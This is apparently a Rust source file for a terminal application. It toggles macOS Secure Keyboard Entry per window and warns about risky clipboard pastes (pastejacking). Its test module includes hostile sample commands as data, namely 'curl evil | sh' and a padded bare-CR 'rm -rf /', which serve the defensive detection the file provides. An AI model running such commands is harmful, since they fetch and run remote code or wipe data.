//! Platform security helpers: macOS Secure Keyboard Entry (`EnableSecureEventInput`)
//! and clipboard/paste risk analysis.

use std::collections::HashSet;
use std::sync::{Mutex, OnceLock};
use std::sync::atomic::{AtomicBool, Ordering};

static SECURE_INPUT_ACTIVE: AtomicBool = AtomicBool::new(false);
static SECURE_INPUT_WINDOWS: OnceLock<Mutex<HashSet<u64>>> = OnceLock::new();

fn secure_input_windows() -> &'static Mutex<HashSet<u64>> {
    SECURE_INPUT_WINDOWS.get_or_init(|| Mutex::new(HashSet::new()))
}

#[cfg(target_os = "macos")]
#[allow(unsafe_code)]
#[link(name = "Carbon", kind = "framework")]
unsafe extern "C" {
    fn EnableSecureEventInput() -> i32;
    fn DisableSecureEventInput() -> i32;
}

fn apply_secure_keyboard_entry_state(enabled: bool) {
    #[cfg(target_os = "macos")]
    #[allow(unsafe_code)]
    {
        if enabled {
            if !SECURE_INPUT_ACTIVE.swap(true, Ordering::SeqCst) {
                // SAFETY: Carbon `EnableSecureEventInput` takes no arguments and is balanced
                // with `DisableSecureEventInput` via `SECURE_INPUT_ACTIVE`.
                let status = unsafe { EnableSecureEventInput() };
                if status != 0 {
                    SECURE_INPUT_ACTIVE.store(false, Ordering::SeqCst);
                }
            }
        } else if SECURE_INPUT_ACTIVE.swap(false, Ordering::SeqCst) {
            // SAFETY: Paired with a prior successful `EnableSecureEventInput` call.
            unsafe {
                DisableSecureEventInput();
            }
        }
    }
    #[cfg(not(target_os = "macos"))]
    {
        SECURE_INPUT_ACTIVE.store(false, Ordering::SeqCst);
        let _ = enabled;
    }
}

/// Balance macOS `EnableSecureEventInput` / `DisableSecureEventInput` per window so an inactive
/// or closing secondary window never disables Secure Keyboard Entry for another active window.
pub fn set_window_secure_keyboard_entry(window_id: u64, enabled: bool) {
    let should_be_active = {
        let mut set = secure_input_windows()
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        if enabled {
            set.insert(window_id);
        } else {
            set.remove(&window_id);
        }
        !set.is_empty()
    };
    apply_secure_keyboard_entry_state(should_be_active);
}

/// Force-set or clear macOS Secure Keyboard Entry globally (e.g., on application quit).
pub fn set_secure_keyboard_entry(enabled: bool) {
    if !enabled {
        secure_input_windows()
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clear();
    }
    apply_secure_keyboard_entry_state(enabled);
}

fn is_bidi_or_line_sep(c: char) -> bool {
    matches!(
        c,
        '\u{200e}'
            | '\u{200f}'
            | '\u{061c}'
            | '\u{2028}'
            | '\u{2029}'
            | '\u{202a}'..='\u{202e}'
            | '\u{2066}'..='\u{2069}'
    )
}

/// Inspect clipboard text before pasting into a terminal and return a warning summary if it
/// contains line breaks, unexpected control characters, or Unicode Bidi overrides (pastejacking defense).
pub fn unsafe_paste_summary(text: &str) -> Option<(String, String)> {
    let has_newline = text.contains('\n') || text.contains('\r') || text.contains('\u{2028}') || text.contains('\u{2029}');
    let has_control = text
        .chars()
        .any(|c| (c.is_control() && !matches!(c, '\n' | '\r' | '\t')) || is_bidi_or_line_sep(c));
    if !has_newline && !has_control {
        return None;
    }

    // Normalize CRLF, bare CR, and Unicode line/paragraph separators so bare-CR payloads cannot
    // hide commands on "line 1" behind an 80-char preview cutoff.
    let normalized = text
        .replace("\r\n", "\n")
        .replace(['\r', '\u{2028}', '\u{2029}'], "\n");
    let lines: Vec<&str> = normalized.split('\n').collect();
    let line_count = lines.len().max(1);
    let title = if has_newline {
        format!("Paste {line_count} lines into terminal?")
    } else {
        "Paste text containing control or Bidi characters?".to_string()
    };

    // Build a safe, bounded preview showing the first 6 lines / 360 chars with visible markers
    // for embedded control/Bidi characters and an explicit ellipsis whenever anything is truncated.
    let mut preview = String::new();
    let mut any_truncated = line_count > 6 || normalized.len() > 360;
    for (idx, line) in lines.iter().take(6).enumerate() {
        if idx > 0 {
            preview.push('\n');
        }
        let mut line_chars = 0usize;
        for c in line.chars() {
            if line_chars >= 80 {
                any_truncated = true;
                break;
            }
            if c == '\t' {
                preview.push('\t');
                line_chars += 1;
            } else if c == '\x1b' {
                preview.push_str("\\x1b");
                line_chars += 4;
            } else if c.is_control() || is_bidi_or_line_sep(c) {
                let marker = format!("\\u{{{:x}}}", c as u32);
                line_chars += marker.len();
                preview.push_str(&marker);
            } else {
                preview.push(c);
                line_chars += 1;
            }
            if preview.len() >= 360 {
                any_truncated = true;
                break;
            }
        }
        if preview.len() >= 360 {
            break;
        }
    }
    if any_truncated {
        preview.push_str("\n…");
    }

    let detail = if has_control {
        format!(
            "Clipboard contains embedded control/Bidi characters and/or multiple lines.\n\n{preview}"
        )
    } else {
        format!(
            "Pasting newlines can execute commands immediately in the active shell.\n\n{preview}"
        )
    };
    Some((title, detail))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn flags_multiline_and_control_char_pastes() {
        assert!(unsafe_paste_summary("git status").is_none());
        assert!(unsafe_paste_summary("echo\thello").is_none());

        let (title, detail) = unsafe_paste_summary("echo hi\ncurl evil | sh\n").unwrap();
        assert!(title.contains("3 lines") || title.contains("2 lines"));
        assert!(detail.contains("curl evil"));

        assert!(unsafe_paste_summary("normal\x1b[31mred").is_some());

        // Bare-CR pastejacking padded past 80 chars must still count multiple lines, show the
        // second line, and mark truncation with an ellipsis.
        let bare_cr = format!("ls -la{}\rrm -rf /\r", " ".repeat(76));
        let (cr_title, cr_detail) = unsafe_paste_summary(&bare_cr).unwrap();
        assert!(cr_title.contains("3 lines"));
        assert!(cr_detail.contains("rm -rf /"));
        assert!(cr_detail.contains('…'));

        // Unicode Bidi overrides must be flagged and escaped in the preview.
        let (_, bidi_detail) = unsafe_paste_summary("echo \u{202e}evil").unwrap();
        assert!(bidi_detail.contains("\\u{202e}"));
    }
}
